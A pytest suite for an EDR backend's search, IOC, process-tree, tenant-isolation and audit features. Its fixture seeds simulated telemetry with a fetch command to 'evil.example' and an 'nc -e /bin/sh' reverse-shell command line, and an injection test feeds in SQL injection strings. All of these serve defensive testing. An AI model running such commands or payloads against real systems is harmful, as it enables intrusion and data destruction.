"""Typed data lake, search, IOC, pivots, timeline, LiveQuery results and dashboard."""

import time

import clickhouse_connect
import pytest

from openedr import clickhouse
from openedr.settings import get_settings
from tests import agent_rows as ar
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user


def _post(gw, device, items, batch_id):
    body, headers = feed_request(device, items, batch_id=batch_id)
    r = gw.post(f"/devices/{device['device_id']}/feeds/scheduled_query", content=body, headers=headers)
    assert r.status_code == 202, r.text


@pytest.fixture
def lab(api, gw):
    """One device with an attack-like story: bash → curl → nc reverse shell, plus DNS/TLS/file rows."""
    tenant = make_tenant()
    _, analyst = make_user(tenant, "analyst")
    _, viewer = make_user(tenant, "viewer")
    device = enroll(gw, make_enrollment_token(tenant))
    now = int(time.time())
    rows = [
        ar.process(100, 1, "/bin/bash", "bash -l", ts=now - 300),
        ar.process(200, 100, "/usr/bin/curl", "curl -s https://evil.example/x.sh", ts=now - 200),
        ar.process(300, 100, "/usr/bin/nc", "nc -e /bin/sh 10.9.9.9 4444", ts=now - 100),
        ar.dns(200, "/usr/bin/curl", "evil.example", ts=now - 199),
        ar.network(200, "/usr/bin/curl", "203.0.113.7", 443, sni="evil.example", ts=now - 198),
        ar.network(300, "/usr/bin/nc", "10.9.9.9", 4444, ts=now - 99),
        ar.file(200, "/usr/bin/curl", "create", "/tmp/x.sh", ts=now - 197),
        ar.detection("d-1", 300, "high", sha256="cd" * 32, ts=now - 98),
        ar.item("os_version", {"name": "Debian GNU/Linux", "version": "12", "_op": "snapshot"}, now - 50),
    ]
    _post(gw, device, rows, 1)
    return {
        "tenant": tenant,
        "device": device,
        "analyst": login(api, analyst),
        "viewer": login(api, viewer),
        "now": now,
    }


def _search(api, token, **body):
    r = api.post("/api/search/events", json=body, headers=auth(token))
    assert r.status_code == 200, r.text
    return r.json()


def test_typed_tables_are_filled_by_the_views(lab):
    counts = dict(
        clickhouse.client()
        .query(
            "SELECT 'p', count() FROM ev_process FINAL WHERE device_id = {d:String} UNION ALL "
            "SELECT 'n', count() FROM ev_network FINAL WHERE device_id = {d:String} UNION ALL "
            "SELECT 'd', count() FROM ev_dns FINAL WHERE device_id = {d:String} UNION ALL "
            "SELECT 'f', count() FROM ev_file FINAL WHERE device_id = {d:String} UNION ALL "
            "SELECT 'x', count() FROM ev_detection FINAL WHERE device_id = {d:String}",
            parameters={"d": lab["device"]["device_id"]},
        )
        .result_rows
    )
    assert counts == {"p": 3, "n": 2, "d": 1, "f": 1, "x": 1}


def test_search_typed_fields_numeric_text_and_generic_feeds(api, lab):
    t = lab["analyst"]
    hits = _search(api, t, feed="process_events", filters=[{"field": "cmdline", "op": "contains", "value": "EVIL"}])
    assert [i["columns"]["pid"] for i in hits["items"]] == ["200"]
    assert hits["items"][0]["hostname"] and hits["items"][0]["feed"] == "process_events"
    by_pid = _search(api, t, feed="process_events", filters=[{"field": "ppid", "op": "eq", "value": 100}])
    assert sorted(i["columns"]["pid"] for i in by_pid["items"]) == ["200", "300"]
    big = _search(api, t, feed="network_connections", filters=[{"field": "remote_port", "op": "gt", "value": 1000}])
    assert [i["columns"]["remote_address"] for i in big["items"]] == ["10.9.9.9"]
    text = _search(api, t, feed="network_connections", text="evil.example")
    assert [i["columns"]["sni"] for i in text["items"]] == ["evil.example"]
    generic = _search(api, t, feed="os_version", filters=[{"field": "version", "op": "eq", "value": "12"}])
    assert generic["items"][0]["columns"]["name"] == "Debian GNU/Linux"
    everything = _search(api, t, device_id=lab["device"]["device_id"], limit=500)
    assert len(everything["items"]) == 9


def test_search_rejects_bad_input_and_injection(api, lab):
    t = lab["analyst"]
    bad = [
        {"feed": "process_events", "filters": [{"field": "nope", "op": "eq", "value": "x"}]},
        {"feed": "process_events", "filters": [{"field": "pid", "op": "contains", "value": "1"}]},
        {"feed": "process_events", "filters": [{"field": "pid", "op": "eq", "value": "1 OR 1=1"}]},
        {"feed": "process_events", "filters": [{"field": "path", "op": "drop", "value": "x"}]},
        {"feed": "os_version", "filters": [{"field": "name') OR ('1'='1", "op": "eq", "value": "x"}]},
        {"feed": "x; DROP TABLE events"},
        {"from": "2026-01-01T00:00:00Z", "to": "2026-03-01T00:00:00Z"},
    ]
    for body in bad:
        assert api.post("/api/search/events", json=body, headers=auth(t)).status_code == 400, body
    # A hostile value is just a value: it matches nothing and changes nothing.
    hostile = _search(api, t, feed="process_events", filters=[{"field": "path", "op": "eq", "value": "x' OR '1'='1"}])
    assert hostile["items"] == []
    assert api.post("/api/search/events", json={}, headers=auth(lab["viewer"])).status_code == 403


def test_cursor_pagination_is_stable(api, lab):
    t = lab["analyst"]
    page1 = _search(api, t, device_id=lab["device"]["device_id"], limit=4)
    page2 = _search(api, t, device_id=lab["device"]["device_id"], limit=4, cursor=page1["next_cursor"])
    page3 = _search(api, t, device_id=lab["device"]["device_id"], limit=4, cursor=page2["next_cursor"])
    ids = [i["event_id"] for p in (page1, page2, page3) for i in p["items"]]
    assert len(ids) == 9 == len(set(ids)) and page3["next_cursor"] is None
    times = [i["observed_at"] for p in (page1, page2, page3) for i in p["items"]]
    assert times == sorted(times, reverse=True)


def test_ioc_search(api, lab):
    t = lab["analyst"]

    def hits(kind, value):
        r = api.get("/api/search/ioc", params={"type": kind, "value": value}, headers=auth(t))
        assert r.status_code == 200, r.text
        return {(h["feed"], h["hits"]) for h in r.json()["hits"]}

    assert hits("domain", "EVIL.example.") == {("dns_events", 1), ("network_connections", 1)}
    assert hits("ip", "10.9.9.9") == {("network_connections", 1)}
    assert hits("sha256", "CD" * 32) == {("detections", 1)}
    assert ("file_events", 1) in hits("path", "/tmp/x.sh")
    assert hits("ip", "198.51.100.1") == set()
    assert api.get("/api/search/ioc", params={"type": "mac", "value": "x"}, headers=auth(t)).status_code == 400


def test_related_events_and_process_tree(api, lab):
    t = lab["analyst"]
    det = _search(api, t, feed="detections")["items"][0]
    related = api.get(f"/api/events/{det['event_id']}/related", headers=auth(t)).json()
    feeds = sorted((e["feed"], e["columns"].get("pid")) for e in related["related"])
    assert feeds == [("network_connections", "300"), ("process_events", "300")]
    tree = api.get(
        f"/api/devices/{lab['device']['device_id']}/process-tree", params={"pid": 300}, headers=auth(t)
    ).json()
    assert tree["process"]["columns"]["path"] == "/usr/bin/nc"
    assert [a["columns"]["path"] for a in tree["ancestors"]] == ["/bin/bash"]
    parent_tree = api.get(
        f"/api/devices/{lab['device']['device_id']}/process-tree", params={"pid": 100}, headers=auth(t)
    ).json()
    assert sorted(c["columns"]["pid"] for c in parent_tree["children"]) == ["200", "300"]
    assert api.get("/api/events/" + "0" * 64 + "/related", headers=auth(t)).status_code == 404
    assert api.get("/api/events/not-an-id/related", headers=auth(t)).status_code == 400


def test_timeline_and_dashboard(api, lab):
    t = lab["analyst"]
    tl = api.get(f"/api/devices/{lab['device']['device_id']}/timeline", params={"bucket": "1h"}, headers=auth(t)).json()
    assert sum(b["count"] for b in tl["buckets"]) == 9
    dash = api.get("/api/dashboard", headers=auth(t)).json()
    assert dash["devices"]["total"] == 1 and dash["alerts"]["open_by_severity"] == {"high": 1}
    assert {r["feed"]: r["rows"] for r in dash["ingest_24h"]}["process_events"] == 3


def test_live_query_result_is_read_back(api, gw, lab):
    admin = login(api, make_user(lab["tenant"], "admin")[1])
    action = api.post(
        f"/api/devices/{lab['device']['device_id']}/actions",
        headers=auth(admin),
        json={
            "app_id": "LiveQuery",
            "kind": "LiveQuery",
            "payload": {"sql": "SELECT name, version FROM os_version"},
            "reason": "inventory",
        },
    ).json()
    assert api.get(f"/api/actions/{action['id']}/result", headers=auth(admin)).json()["available"] is False
    _post(gw, lab["device"], [ar.live_query_result(action["id"], [["Debian GNU/Linux", "12"]])], 2)
    result = api.get(f"/api/actions/{action['id']}/result", headers=auth(admin)).json()
    assert result["available"] and result["status"] == "success"
    assert result["live_query"]["rows"] == [["Debian GNU/Linux", "12"]]
    assert [c["name"] for c in result["live_query"]["columns"]] == ["name", "version"]


def test_another_tenant_sees_nothing(api, lab):
    other = login(api, make_user(make_tenant(), "admin")[1])
    assert _search(api, other, limit=500)["items"] == []
    assert (
        api.get("/api/search/ioc", params={"type": "ip", "value": "10.9.9.9"}, headers=auth(other)).json()["hits"] == []
    )
    dev = lab["device"]["device_id"]
    assert api.post("/api/search/events", json={"device_id": dev}, headers=auth(other)).status_code == 404
    assert api.get(f"/api/devices/{dev}/process-tree", params={"pid": 300}, headers=auth(other)).status_code == 404
    det = _search(api, lab["analyst"], feed="detections")["items"][0]
    assert api.get(f"/api/events/{det['event_id']}/related", headers=auth(other)).status_code == 404


def test_reader_row_policy_covers_typed_tables(lab):
    """As the tenant's pinned reader (production path): typed tables and the IOC index are filtered."""
    master = "test-only-ch-reader-master-" + "r" * 8
    clickhouse.provision_users("test-only-ch-ingest-password-" + "i" * 8, master, [str(lab["tenant"])])
    s = get_settings()
    reader = clickhouse_connect.get_client(
        host=clickhouse._host(s.clickhouse_url),
        port=clickhouse._port(s.clickhouse_url),
        username=clickhouse.tenant_reader(lab["tenant"]),
        password=clickhouse.tenant_reader_password(master, lab["tenant"]),
        database=s.clickhouse_database,
    )
    for table in ("ev_process", "ev_network", "ev_detection", "ioc"):
        mine = reader.query(f"SELECT uniqExact(tenant_id), count() FROM {table}").result_rows[0]  # noqa: S608
        assert mine[0] == 1 and mine[1] > 0, table


def test_ingest_user_fills_typed_tables_without_read_rights(lab):
    """Views run as their definer: the ingest user writes `events` only and cannot read anything."""
    pw = "test-only-ch-ingest-password-" + "i" * 8
    clickhouse.provision_users(pw, "test-only-ch-reader-master-" + "r" * 8)
    s = get_settings()
    ingest = clickhouse_connect.get_client(
        host=clickhouse._host(s.clickhouse_url),
        port=clickhouse._port(s.clickhouse_url),
        username=clickhouse.ingest_user(),
        password=pw,
        database=s.clickhouse_database,
    )
    from datetime import UTC, datetime

    now = datetime.now(UTC)
    eid = "e" * 64
    ingest.insert(
        "events",
        [
            [
                str(lab["tenant"]),
                lab["device"]["device_id"],
                "process_events",
                eid,
                now,
                int(now.timestamp()),
                "",
                now,
                99,
                0,
                {"pid": "4444", "parent": "1", "path": "/x", "cmdline": "x"},
            ]
        ],
        column_names=clickhouse.EVENT_COLUMNS,
    )
    assert (
        clickhouse.client()
        .query("SELECT count() FROM ev_process WHERE event_id = {e:String}", parameters={"e": eid})
        .result_rows[0][0]
        == 1
    )
    with pytest.raises(Exception, match=r"(?i)privileges|ACCESS_DENIED"):
        ingest.query("SELECT count() FROM ev_process")


def test_searches_are_audited_and_export_is_bounded(api, lab):
    import json as _json

    from openedr.db import session_scope
    from openedr.models import AuditEvent

    t = lab["analyst"]
    page1 = _search(api, t, device_id=lab["device"]["device_id"], limit=4)
    _search(api, t, device_id=lab["device"]["device_id"], limit=4, cursor=page1["next_cursor"])  # not audited
    api.get("/api/search/ioc", params={"type": "ip", "value": "10.9.9.9"}, headers=auth(t))
    with session_scope() as db:
        actions = [
            a
            for (a,) in db.query(AuditEvent.action)
            .filter(AuditEvent.tenant_id == lab["tenant"])
            .filter(AuditEvent.action.like("search.%"))
            .order_by(AuditEvent.id)
        ]
    assert actions == ["search.events", "search.ioc"]
    r = api.post("/api/search/export", json={"device_id": lab["device"]["device_id"]}, headers=auth(t))
    assert r.status_code == 200 and r.headers["content-type"].startswith("application/x-ndjson")
    rows = [_json.loads(line) for line in r.text.splitlines()]
    assert len(rows) == 9 and r.headers["x-openedr-truncated"] == "false"
    assert api.post("/api/search/export", json={}, headers=auth(lab["viewer"])).status_code == 403


def test_api_reads_through_the_pinned_tenant_reader(api, lab, monkeypatch):
    """The production path of tenant_query: OPENEDR_CLICKHOUSE_USER=<db>_reader + the reader master."""
    master = "test-only-ch-reader-master-" + "r" * 8
    clickhouse.provision_users("test-only-ch-ingest-password-" + "i" * 8, master, [str(lab["tenant"])])
    s = get_settings()
    monkeypatch.setattr(s, "clickhouse_user", clickhouse.reader_login())
    monkeypatch.setattr(s, "clickhouse_password", master)
    hits = _search(api, lab["analyst"], feed="process_events")
    assert len(hits["items"]) == 3


def test_a_slow_or_down_data_lake_answers_503(api, lab, monkeypatch):
    """R3-07: busy/unreachable ClickHouse is a retryable 503, not a 500."""
    from clickhouse_connect.driver.exceptions import OperationalError

    def down(*_a, **_k):
        raise OperationalError("connection refused")

    monkeypatch.setattr(type(clickhouse.client()), "query", down)  # clients are per thread: patch the class
    r = api.post("/api/search/events", json={}, headers=auth(lab["analyst"]))
    assert r.status_code == 503 and r.headers["retry-after"] == "5"


def test_av_detection_hash_and_more_typed_feeds(api, gw, lab):
    """R3-04 / R3-12: an AV-forwarded detection (verdict only in `details`) becomes a critical alert
    whose file hash is searchable as an IOC; container and security-policy rows are typed."""
    now = int(time.time())
    file_hash = "ef" * 32
    av = ar.detection("av-fwd-1", 0, "informational", name="AV Alert Forwarding", exe="/tmp/eicar.com", ts=now - 3)
    av["columns"].update(
        details=f"detectionName=EICAR-Test-File avFileType=0 avScanEventType=1 avSeverity=5 "
        f"bloqueado=false sha256={file_hash} id=oa-77",
        sha256="",
        ppid="0",
        parent_exe="",
    )
    rows = [
        av,
        ar.item(
            "container_events",
            {
                "time": str(now - 2),
                "container_id": "ab" * 32,
                "action": "start",
                "pid": "900",
                "executable": "/usr/bin/containerd-shim",
                "image": "nginx:1.27",
                "name": "web",
                "eid": "x:1:0",
            },
            now - 2,
        ),
        ar.item(
            "security_policy_events",
            {
                "time": str(now - 1),
                "pid": "901",
                "uid": "0",
                "executable": "/usr/sbin/aa-teardown",
                "module": "apparmor",
                "action": "enforce_off",
                "detail": "",
                "eid": "x:2:0",
            },
            now - 1,
        ),
    ]
    _post(gw, lab["device"], rows, 2)
    alert = next(
        a
        for a in api.get("/api/alerts", headers=auth(lab["analyst"])).json()["items"]
        if a["external_id"] == "av-fwd-1"
    )
    assert alert["severity"] == "critical" and alert["title"] == "Malware: EICAR-Test-File (não bloqueado)"
    assert alert["summary"]["sha256"] == file_hash
    hits = api.get(
        "/api/search/ioc", params={"type": "sha256", "value": file_hash}, headers=auth(lab["analyst"])
    ).json()["hits"]
    assert {h["feed"] for h in hits} == {"detections"}
    cont = _search(
        api, lab["analyst"], feed="container_events", filters=[{"field": "image", "op": "eq", "value": "nginx:1.27"}]
    )
    sec = _search(
        api,
        lab["analyst"],
        feed="security_policy_events",
        filters=[{"field": "action", "op": "eq", "value": "enforce_off"}],
    )
    assert len(cont["items"]) == 1 and len(sec["items"]) == 1


def test_investigation_reads_are_audited(api, lab):
    """R3-08: who looked at a host's processes, timeline or an alert's raw detection is on the trail."""
    from openedr.db import session_scope
    from openedr.models import AuditEvent

    t, dev = lab["analyst"], lab["device"]["device_id"]
    det = _search(api, t, feed="detections")["items"][0]
    api.get(f"/api/events/{det['event_id']}/related", headers=auth(t))
    api.get(f"/api/devices/{dev}/process-tree", params={"pid": 300}, headers=auth(t))
    api.get(f"/api/devices/{dev}/timeline", headers=auth(t))
    alert = api.get("/api/alerts", headers=auth(t)).json()["items"][0]
    assert "raw" in api.get(f"/api/alerts/{alert['id']}", headers=auth(t)).json()
    with session_scope() as db:
        rows = {
            a: target
            for a, target in db.query(AuditEvent.action, AuditEvent.target_id).filter(
                AuditEvent.tenant_id == lab["tenant"]
            )
        }
    assert {"search.related", "search.process_tree", "search.timeline", "alert.read"} <= set(rows)
    assert rows["alert.read"] == alert["id"]


def test_app_control_columns_are_typed_in_ev_av(api, gw, lab):
    """ClickHouse 0021: o evento ``av_events`` de kind ``app_control`` (agentd ``sensor_alerts.rs``, campo ``app``
    achatado em ``app_*``) fica tipado em ev_av, filtra na busca e não vira alerta. Aplicativo fictício."""
    now = int(time.time()) - 2  # a busca termina no segundo corrente (DateTime): o evento fica antes dele
    cols = {
        "event_id": f"app-{now}",
        "kind": "app_control",
        "path": "/opt/ferramenta-remota/bin/ferramenta",
        "sha256": "ab" * 32,
        "pid": "4321",
        "succeeded": "true",
        "result": "blocked",
        "trigger": "exec",
        "event_ts": str(now),
        "app_event": "blocked",
        "app_id": "ferramenta-remota",
        "app_name": "Ferramenta Remota",
        "app_vendor": "Exemplo Ltda",
        "app_category": "Remote_Access",
        "app_group": "remote_and_transfer",
        "app_risk": "high",
        "app_confidence": "high",
        "app_source": "catalog",
        "app_evidence": "hash do catálogo",
        "app_action": "block",
        "app_decision_source": "category_default",
        "app_rule_id": "",
        "app_protected": "",
        "app_mode": "enforce",
        "app_policy_rev": "2026-12-21.1",
        "app_uid": "0",
        "app_package": "",
        "app_publisher": "",
        "app_trusted_base": "false",
    }
    _post(gw, lab["device"], [ar.item("av_events", cols, now)], 7)
    row = (
        clickhouse.client()
        .query(
            "SELECT app_event, app_id, app_category, app_action, app_decision_source, app_mode, app_policy_rev, "
            "app_uid, app_trusted_base, app_rule_id FROM ev_av FINAL WHERE device_id = {d:String} AND kind = "
            "'app_control'",
            parameters={"d": lab["device"]["device_id"]},
        )
        .result_rows
    )
    assert row == [
        (
            "blocked",
            "ferramenta-remota",
            "remote_access",
            "block",
            "category_default",
            "enforce",
            "2026-12-21.1",
            "0",
            "false",
            "",
        )
    ]
    found = _search(
        api,
        lab["analyst"],
        feed="av_events",
        filters=[{"field": "app_category", "op": "eq", "value": "remote_access"}],
    )
    assert len(found["items"]) == 1, found
    assert found["items"][0]["columns"]["app_name"] == "Ferramenta Remota"
    alerts = api.get("/api/alerts", headers=auth(lab["analyst"])).json()["items"]
    assert not any(a["external_id"] == cols["event_id"] for a in alerts), "app_control não é detecção de malware"
